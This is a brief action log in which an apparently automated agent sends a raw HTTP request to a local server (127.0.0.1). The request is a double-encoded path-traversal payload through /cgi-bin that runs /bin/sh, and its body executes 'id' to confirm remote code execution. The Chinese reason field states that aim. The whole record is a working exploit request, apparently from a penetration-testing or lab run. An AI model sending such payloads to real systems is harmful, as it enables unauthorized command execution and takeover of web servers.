# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"通过 /cgi-bin 双重编码穿越执行 /bin/sh 验证 RCE","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"no","packet":"POST /cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/bin/sh HTTP/1.1\r\nHost: 127.0.0.1:32935\r\nUser-Agent: curl/7.68.0\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 25\r\nConnection: close\r\n\r\necho Content-Type: text/plain; echo; id","timeout":10},"identifier":"cgi_rce_sh"}
```

